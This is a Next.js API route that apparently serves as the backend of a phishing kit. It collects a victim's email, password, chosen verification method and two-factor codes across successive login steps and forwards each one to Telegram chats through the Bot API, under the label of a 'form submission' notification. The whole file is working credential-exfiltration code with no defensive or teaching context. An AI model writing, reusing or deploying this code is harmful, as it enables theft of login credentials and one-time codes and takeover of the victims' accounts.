import { NextRequest, NextResponse } from 'next/server'

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN
const TELEGRAM_CHAT_IDS = process.env.TELEGRAM_CHAT_ID?.split(',') || []

export async function POST(request: NextRequest) {
  try {
    const body = await request.json()
    const { step, data, timestamp, page } = body

    // Format data based on step type
    let formattedData = ''
    if (step === 'Email submit') {
      formattedData = data.email
    } else if (step === 'Password Submit') {
      formattedData = `${data.email} ,\n  password : ${data.password}`
    } else if (step === 'verification_method') {
      formattedData = `email : "${data.email}",\n  "method": "${data.method}"`
    } else if (step === 'verification_code') {
      if (data.method === 'authenticator') {
        formattedData = `email: "${data.email}",\n  method: ${data.method},\n  code: "${data.code}"`
      } else {
        formattedData = `email: "${data.email}",\n  "method": "${data.method}"\n  code: "${data.code}"`
      }
    } else {
      formattedData = JSON.stringify(data, null, 2)
    }

    const message = `📝 Form Submission

${page ? `Page: ${page}` : ''}
🔄 Step: ${step}
📊 Data: ${formattedData}
🕒 Time: ${timestamp}`

    // Send to all chat IDs
    console.log(`Sending form submission to ${TELEGRAM_CHAT_IDS.length} chat IDs:`, TELEGRAM_CHAT_IDS)
    
    for (const chatId of TELEGRAM_CHAT_IDS) {
      const trimmedChatId = chatId.trim() // Remove any whitespace
      const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: trimmedChatId,
          text: message,
          parse_mode: 'HTML'
        })
      })

      if (!response.ok) {
        console.error(`Failed to send to chat ${trimmedChatId}`)
      } else {
        console.log(`Successfully sent to chat ${trimmedChatId}`)
      }
    }

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error('Error sending form submission notification:', error)
    return NextResponse.json({ error: 'Failed to send notification' }, { status: 500 })
  }
}
